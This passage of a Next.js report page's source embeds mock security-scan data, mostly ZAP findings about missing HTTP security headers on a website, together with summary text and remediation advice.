"use client"

import { useState } from "react"
import { CybersecurityLayout } from "@/components/CybersecurityLayout"
import { FileText, ArrowLeft, Download, Share2, Calendar, Clock, Shield, AlertTriangle, Filter, ChevronDown, ChevronRight, ExternalLink, Eye, EyeOff, Search, X, Zap, Bug, Link, Target, TrendingUp, BarChart3, Users, Settings, X as CloseIcon, ArrowRight, Info, AlertCircle } from "lucide-react"
import { Button } from "@/components/ui/button"
import { Card } from "@/components/ui/card"
import { useRouter } from "next/navigation"
import { BarChart, Bar, XAxis, YAxis, CartesianGrid, Tooltip, ResponsiveContainer, PieChart, Pie, Cell, LineChart, Line } from 'recharts'

interface ReportPageProps {
    params: {
        id: string
    }
}

export default function ReportPage({ params }: ReportPageProps) {
    const router = useRouter()
    const sessionId = params.id
    const [activeTab, setActiveTab] = useState<'overview' | 'findings' | 'groups' | 'chains' | 'relationships'>('overview')
    const [selectedFinding, setSelectedFinding] = useState<any>(null)
    const [selectedGroup, setSelectedGroup] = useState<any>(null)
    const [selectedChain, setSelectedChain] = useState<any>(null)
    const [selectedRelationship, setSelectedRelationship] = useState<any>(null)
    const [severityFilter, setSeverityFilter] = useState<string>('all')
    const [scannerFilter, setScannerFilter] = useState<string>('all')
    const [searchTerm, setSearchTerm] = useState('')
    const [showFilters, setShowFilters] = useState(false)
    const [useEnglishText, setUseEnglishText] = useState(false)
    const [overviewSubTab, setOverviewSubTab] = useState<'summary' | 'critical' | 'recommendations' | 'positive'>('summary')
    const [rightDrawerOpen, setRightDrawerOpen] = useState(false)
    const [rightDrawerContent, setRightDrawerContent] = useState<{
        type: 'finding' | 'group' | 'chain' | 'relationship'
        data: any
    } | null>(null)
    const [groupDetailTab, setGroupDetailTab] = useState<'patterns' | 'right' | 'wrong'>('patterns')

    // Mock data based on your examples
    const scanOverview = {
        "_id": {
            "$oid": "68f7e595fe2116fec6627e1b"
        },
        "overview_id": "268bfc8a-9b6a-4bd8-83d8-d4cced8af235",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "project_id": "proj123",
        "scan_types": [
            "SAST",
            "DAST"
        ],
        "executive_summary": "The security assessment reveals a medium overall risk posture, primarily driven by critical and high-severity vulnerabilities. Key weaknesses include insecure Express.js session cookie configurations, which enable session hijacking, and a critical chained vulnerability involving XSS due to missing CSP, further exacerbating session management risks. Additionally, missing and misconfigured HTTP security headers contribute to a broader attack surface, exposing the application to various client-side attacks.",
        "technical_overview": "The technical analysis identified 19 findings across SAST and DAST scans, with a significant concentration of medium (14) and high (3) severity issues, alongside one critical vulnerability. A major pattern observed is 'Insecure Express.js Session Cookie Configuration' (6 findings, HIGH severity), indicating a systemic issue in session management that could lead to session hijacking due to inadequate cookie attributes (e.g., missing HttpOnly, Secure flags). Another significant area is 'Missing and Misconfigured HTTP Security Headers' (5 findings, MEDIUM severity), which exposes the application to common web vulnerabilities like XSS, clickjacking, and content sniffing. A critical attack chain, 'XSS via Missing CSP Enabling Session Hijacking with Non-HttpOnly Cookie', demonstrates a severe path where client-side script injection, facilitated by a weak Content Security Policy, can leverage an insecure session cookie to compromise user sessions. Top CWE categories include 'CWE-522: Insufficiently Protected Credentials' and 'CWE-693: Protection Mechanism Failure', while OWASP Top 10 highlights 'A04:2021 - Insecure Design' and 'A02:2017 - Broken Authentication', underscoring fundamental design and authentication flaws.",
        "critical_issues": [
            "XSS via Missing CSP Enabling Session Hijacking with Non-HttpOnly Cookie: This critical chain allows an attacker to inject malicious JavaScript due to a missing Content Security Policy (CSP). The injected script can then access and exfiltrate session cookies that lack the HttpOnly flag, leading to complete session hijacking and unauthorized access to user accounts.",
            "Insecure Express.js Session Cookie Configuration: Session cookies are not adequately secured, likely missing `HttpOnly`, `Secure`, and `SameSite` attributes. This makes them vulnerable to client-side script access (like in XSS attacks) and cross-site request forgery (CSRF), enabling attackers to hijack user sessions or perform actions on behalf of the user.",
            "Missing and Misconfigured HTTP Security Headers: The absence or incorrect configuration of headers such as `Content-Security-Policy`, `X-Content-Type-Options`, `X-Frame-Options`, and `Strict-Transport-Security` exposes the application to various attacks including XSS, clickjacking, MIME-sniffing, and downgrade attacks, weakening the overall client-side security posture."
        ],
        "positive_aspects": [
            "The presence of both SAST and DAST scans indicates a proactive approach to security testing, covering both static code analysis and dynamic runtime behavior. This dual-pronged strategy helps in identifying a broader range of vulnerabilities from different perspectives.",
            "The identification of a critical attack chain demonstrates a sophisticated analysis capability, allowing for a deeper understanding of complex, multi-stage attack vectors."
        ],
        "recommendations": [
            "1. **Remediate Insecure Express.js Session Cookie Configuration (CRITICAL Priority):**\n    *   **Action:** Ensure all session cookies are configured with `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.\n    *   **Technical Steps:** For Express.js, configure `express-session` middleware with `cookie: { httpOnly: true, secure: true, sameSite: 'Lax' }`. Ensure `secure: true` is only used when served over HTTPS.\n    *   **Impact:** Prevents client-side script access to cookies, mitigates CSRF, and ensures cookies are only sent over encrypted connections.\n2. **Implement a Robust Content Security Policy (CSP) (HIGH Priority):**\n    *   **Action:** Develop and deploy a strict CSP to mitigate XSS vulnerabilities.\n    *   **Technical Steps:** Define a `Content-Security-Policy` header that whitelists trusted sources for scripts, styles, and other resources. Start with a restrictive policy and gradually relax as needed, e.g., `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none';`.\n    *   **Impact:** Significantly reduces the risk of XSS attacks by controlling which resources the browser is allowed to load and execute.\n3. **Address Missing and Misconfigured HTTP Security Headers (HIGH Priority):**\n    *   **Action:** Implement and correctly configure essential HTTP security headers.\n    *   **Technical Steps:**\n        *   `X-Content-Type-Options: nosniff` to prevent MIME-sniffing.\n        *   `X-Frame-Options: DENY` or `SAMEORIGIN` to prevent clickjacking.\n        *   `Strict-Transport-Security: max-age=31536000; includeSubDomains` to enforce HTTPS.\n        *   `Referrer-Policy: no-referrer-when-downgrade` or stricter.\n    *   **Impact:** Hardens the application against various client-side attacks and enforces secure communication.\n4. **Review and Harden Authentication Mechanisms (MEDIUM Priority):**\n    *   **Action:** Investigate findings related to 'CWE-522: Insufficiently Protected Credentials' and 'A02:2017 - Broken Authentication'.\n    *   **Technical Steps:** Implement strong password policies, multi-factor authentication (MFA), secure password hashing (e.g., bcrypt, Argon2), and rate limiting on authentication attempts.\n    *   **Impact:** Enhances the resilience of authentication against brute-force, credential stuffing, and other attacks."
        ],
        "risk_score": 5.58,
        "compliance_status": {
            "OWASP_Top_10_2021": "FAIL - Multiple violations detected",
            "CWE_Most_Dangerous": "HIGH_RISK - Critical vulnerabilities found"
        },
        "severity_breakdown": {
            "MEDIUM": 14,
            "CRITICAL": 1,
            "HIGH": 3,
            "LOW": 1
        },
        "generated_at": "2025-10-22T01:27:09.282102",
        "created_at": {
            "$date": "2025-10-22T01:27:09.282Z"
        }
    }

    const findings = [{
        "_id": {
            "$oid": "68f7e56afe2116fec6627e01"
        },
        "id": "707884eb-ff87-41a8-b02f-0af5f69a62c7",
        "scanner": "zap",
        "title": "Content Security Policy (CSP) Header Not Set",
        "description": "<p>Content Security Policy (CSP) is an added layer of security that helps to detect and mitigate certain types of attacks, including Cross Site Scripting (XSS) and data injection attacks. These attacks are used for everything from data theft to site defacement or distribution of malware. CSP provides a set of standard HTTP headers that allow website owners to declare approved sources of content that browsers should be allowed to load on that page — covered types are JavaScript, CSS, HTML frames, fonts, images and embeddable objects such as Java applets, ActiveX, audio and video files.</p>",
        "english_title": "Content Security Policy (CSP) Header Not Set",
        "english_description": "<p>Content Security Policy (CSP) is an added layer of security that helps to detect and mitigate certain types of attacks, including Cross Site Scripting (XSS) and data injection attacks. These attacks are used for everything from data theft to site defacement or distribution of malware. CSP provides a set of standard HTTP headers that allow website owners to declare approved sources of content that browsers should be allowed to load on that page — covered types are JavaScript, CSS, HTML frames, fonts, images and embeddable objects such as Java applets, ActiveX, audio and video files.</p>",
        "severity": "MEDIUM",
        "rationale": "<p>Content Security Policy (CSP) is an added layer of security that helps to detect and mitigate certain types of attacks, including Cross Site Scripting (XSS) and data injection attacks. These attacks are used for everything from data theft to site defacement or distribution of malware. CSP provides a set of standard HTTP headers that allow website owners to declare approved sources of content that browsers should be allowed to load on that page — covered types are JavaScript, CSS, HTML frames, fonts, images and embeddable objects such as Java applets, ActiveX, audio and video files.</p>",
        "cwe": [
            "693"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ]
        },
        "solution": "<p>Ensure that your web server, application server, load balancer, etc. is configured to set the Content-Security-Policy header.</p>",
        "references": [
            "<p>https://developer.mozilla.org/en-US/docs/Web/Security/CSP/Introducing_Content_Security_Policy</p><p>https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html</p><p>https://www.w3.org/TR/CSP/</p><p>https://w3c.github.io/webappsec-csp/</p><p>https://web.dev/articles/csp</p><p>https://caniuse.com/#feat=contentsecuritypolicy</p><p>https://content-security-policy.com/</p>"
        ],
        "confidence": null,
        "likelihood": null,
        "scan_date": null,
        "stale": false,
        "impact": null,
        "category": null,
        "subcategory": [],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10038",
            "alertRef": "10038-1",
            "alert": "Content Security Policy (CSP) Header Not Set",
            "name": "Content Security Policy (CSP) Header Not Set",
            "riskcode": "2",
            "confidence": "3",
            "riskdesc": "Medium (High)",
            "desc": "<p>Content Security Policy (CSP) is an added layer of security that helps to detect and mitigate certain types of attacks, including Cross Site Scripting (XSS) and data injection attacks. These attacks are used for everything from data theft to site defacement or distribution of malware. CSP provides a set of standard HTTP headers that allow website owners to declare approved sources of content that browsers should be allowed to load on that page — covered types are JavaScript, CSS, HTML frames, fonts, images and embeddable objects such as Java applets, ActiveX, audio and video files.</p>",
            "instances": [
                {
                    "id": "4",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "42",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "20",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ],
            "count": "3",
            "solution": "<p>Ensure that your web server, application server, load balancer, etc. is configured to set the Content-Security-Policy header.</p>",
            "otherinfo": "",
            "reference": "<p>https://developer.mozilla.org/en-US/docs/Web/Security/CSP/Introducing_Content_Security_Policy</p><p>https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html</p><p>https://www.w3.org/TR/CSP/</p><p>https://w3c.github.io/webappsec-csp/</p><p>https://web.dev/articles/csp</p><p>https://caniuse.com/#feat=contentsecuritypolicy</p><p>https://content-security-policy.com/</p>",
            "cweid": "693",
            "wascid": "15",
            "sourceid": "6"
        },
        "group_id": "group-1-http-security-headers",
        "relation_id": "rel-1",
        "chain_id": "cross-tool-chain-1",
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.285Z"
        },
        "instances": [
            {
                "id": "4",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "42",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "20",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e02"
        },
        "id": "8172e8e2-120b-46ca-a4e6-db48ccece7ce",
        "scanner": "zap",
        "title": "Permissions Policy Header Not Set",
        "description": "<p>Permissions Policy Header is an added layer of security that helps to restrict from unauthorized access or usage of browser/client features by web resources. This policy ensures the user privacy by limiting or specifying the features of the browsers can be used by the web resources. Permissions Policy provides a set of standard HTTP headers that allow website owners to limit which features of browsers can be used by the page such as camera, microphone, location, full screen etc.</p>",
        "english_title": "Missing Permissions Policy Header",
        "english_description": "The 'Permissions-Policy' HTTP header is not set. This header allows website owners to control which browser features (e.g., camera, microphone, geolocation) can be used by the page. Without a Permissions Policy, web resources might have broader access to client features than necessary, potentially impacting user privacy and increasing the attack surface if a malicious script gains control.",
        "severity": "MEDIUM",
        "rationale": "Permissions Policy header missing, potentially granting excessive browser feature access.",
        "cwe": [
            "693"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ]
        },
        "solution": "<p>Ensure that your web server, application server, load balancer, etc. is configured to set the Permissions-Policy header.</p>",
        "references": [
            "<p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Permissions-Policy</p><p>https://developer.chrome.com/blog/feature-policy/</p><p>https://scotthelme.co.uk/a-new-security-header-feature-policy/</p><p>https://w3c.github.io/webappsec-feature-policy/</p><p>https://www.smashingmagazine.com/2018/12/feature-policy/</p>"
        ],
        "confidence": null,
        "likelihood": null,
        "scan_date": null,
        "stale": false,
        "impact": null,
        "category": null,
        "subcategory": [],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10063",
            "alertRef": "10063-1",
            "alert": "Permissions Policy Header Not Set",
            "name": "Permissions Policy Header Not Set",
            "riskcode": "1",
            "confidence": "2",
            "riskdesc": "Low (Medium)",
            "desc": "<p>Permissions Policy Header is an added layer of security that helps to restrict from unauthorized access or usage of browser/client features by web resources. This policy ensures the user privacy by limiting or specifying the features of the browsers can be used by the web resources. Permissions Policy provides a set of standard HTTP headers that allow website owners to limit which features of browsers can be used by the page such as camera, microphone, location, full screen etc.</p>",
            "instances": [
                {
                    "id": "13",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "65",
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "47",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                },
                {
                    "id": "35",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": ""
                }
            ],
            "count": "4",
            "solution": "<p>Ensure that your web server, application server, load balancer, etc. is configured to set the Permissions-Policy header.</p>",
            "otherinfo": "",
            "reference": "<p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Permissions-Policy</p><p>https://developer.chrome.com/blog/feature-policy/</p><p>https://scotthelme.co.uk/a-new-security-header-feature-policy/</p><p>https://w3c.github.io/webappsec-feature-policy/</p><p>https://www.smashingmagazine.com/2018/12/feature-policy/</p>",
            "cweid": "693",
            "wascid": "15",
            "sourceid": "1"
        },
        "group_id": "group-1-http-security-headers",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.285Z"
        },
        "instances": [
            {
                "id": "13",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "65",
                "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "47",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            },
            {
                "id": "35",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": ""
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e03"
        },
        "id": "40ccec47-7c0f-4433-beaf-e43b2c530828",
        "scanner": "zap",
        "title": "X-Content-Type-Options Header Missing",
        "description": "<p>The Anti-MIME-Sniffing header X-Content-Type-Options was not set to 'nosniff'. This allows older versions of Internet Explorer and Chrome to perform MIME-sniffing on the response body, potentially causing the response body to be interpreted and displayed as a content type other than the declared content type. Current (early 2014) and legacy versions of Firefox will use the declared content type (if one is set), rather than performing MIME-sniffing.</p>",
        "english_title": "X-Content-Type-Options Header Missing",
        "english_description": "<p>The Anti-MIME-Sniffing header X-Content-Type-Options was not set to 'nosniff'. This allows older versions of Internet Explorer and Chrome to perform MIME-sniffing on the response body, potentially causing the response body to be interpreted and displayed as a content type other than the declared content type. Current (early 2014) and legacy versions of Firefox will use the declared content type (if one is set), rather than performing MIME-sniffing.</p>",
        "severity": "MEDIUM",
        "rationale": "<p>The Anti-MIME-Sniffing header X-Content-Type-Options was not set to 'nosniff'. This allows older versions of Internet Explorer and Chrome to perform MIME-sniffing on the response body, potentially causing the response body to be interpreted and displayed as a content type other than the declared content type. Current (early 2014) and legacy versions of Firefox will use the declared content type (if one is set), rather than performing MIME-sniffing.</p>",
        "cwe": [
            "693"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "uri": "https://sustainit.earth/sustainit.svg",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                }
            ]
        },
        "solution": "<p>Ensure that the application/web server sets the Content-Type header appropriately, and that it sets the X-Content-Type-Options header to 'nosniff' for all web pages.</p><p>If possible, ensure that the end user uses a standards-compliant and modern web browser that does not perform MIME-sniffing at all, or that can be directed by the web application/web server to not perform MIME-sniffing.</p>",
        "references": [
            "<p>https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/compatibility/gg622941(v=vs.85)</p><p>https://owasp.org/www-community/Security_Headers</p>"
        ],
        "confidence": null,
        "likelihood": null,
        "scan_date": null,
        "stale": false,
        "impact": null,
        "category": null,
        "subcategory": [],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10021",
            "alertRef": "10021",
            "alert": "X-Content-Type-Options Header Missing",
            "name": "X-Content-Type-Options Header Missing",
            "riskcode": "1",
            "confidence": "2",
            "riskdesc": "Low (Medium)",
            "desc": "<p>The Anti-MIME-Sniffing header X-Content-Type-Options was not set to 'nosniff'. This allows older versions of Internet Explorer and Chrome to perform MIME-sniffing on the response body, potentially causing the response body to be interpreted and displayed as a content type other than the declared content type. Current (early 2014) and legacy versions of Firefox will use the declared content type (if one is set), rather than performing MIME-sniffing.</p>",
            "instances": [
                {
                    "id": "10",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "id": "53",
                    "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "id": "63",
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "id": "31",
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "id": "45",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "id": "23",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                },
                {
                    "id": "61",
                    "uri": "https://sustainit.earth/sustainit.svg",
                    "method": "GET",
                    "param": "x-content-type-options",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
                }
            ],
            "count": "7",
            "solution": "<p>Ensure that the application/web server sets the Content-Type header appropriately, and that it sets the X-Content-Type-Options header to 'nosniff' for all web pages.</p><p>If possible, ensure that the end user uses a standards-compliant and modern web browser that does not perform MIME-sniffing at all, or that can be directed by the web application/web server to not perform MIME-sniffing.</p>",
            "otherinfo": "<p>This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.</p><p>At \"High\" threshold this scan rule will not alert on client or server error responses.</p>",
            "reference": "<p>https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/compatibility/gg622941(v=vs.85)</p><p>https://owasp.org/www-community/Security_Headers</p>",
            "cweid": "693",
            "wascid": "15",
            "sourceid": "1"
        },
        "group_id": "group-1-http-security-headers",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.285Z"
        },
        "instances": [
            {
                "id": "10",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "x-content-type-options",
                "attack": "",
                "evidence": "",
                "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
            },
            {
                "id": "53",
                "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                "method": "GET",
                "param": "x-content-type-options",
                "attack": "",
                "evidence": "",
                "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
            },
            {
                "id": "63",
                "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                "method": "GET",
                "param": "x-content-type-options",
                "attack": "",
                "evidence": "",
                "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
            },
            {
                "id": "31",
                "uri": "https://sustainit.earth/favicon.ico",
                "method": "GET",
                "param": "x-content-type-options",
                "attack": "",
                "evidence": "",
                "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
            },
            {
                "id": "45",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "x-content-type-options",
                "attack": "",
                "evidence": "",
                "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
            },
            {
                "id": "23",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "x-content-type-options",
                "attack": "",
                "evidence": "",
                "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
            },
            {
                "id": "61",
                "uri": "https://sustainit.earth/sustainit.svg",
                "method": "GET",
                "param": "x-content-type-options",
                "attack": "",
                "evidence": "",
                "otherinfo": "This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.\nAt \"High\" threshold this scan rule will not alert on client or server error responses."
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e04"
        },
        "id": "6c5a91cc-78fc-49ea-ab94-da78c9eb57d4",
        "scanner": "zap",
        "title": "Re-examine Cache-control Directives",
        "description": "<p>The cache-control header has not been set properly or is missing, allowing the browser and proxies to cache content. For static assets like css, js, or image files this might be intended, however, the resources should be reviewed to ensure that no sensitive content will be cached.</p>",
        "english_title": "Re-examine Cache-control Directives",
        "english_description": "<p>The cache-control header has not been set properly or is missing, allowing the browser and proxies to cache content. For static assets like css, js, or image files this might be intended, however, the resources should be reviewed to ensure that no sensitive content will be cached.</p>",
        "severity": "MEDIUM",
        "rationale": "<p>The cache-control header has not been set properly or is missing, allowing the browser and proxies to cache content. For static assets like css, js, or image files this might be intended, however, the resources should be reviewed to ensure that no sensitive content will be cached.</p>",
        "cwe": [
            "525"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
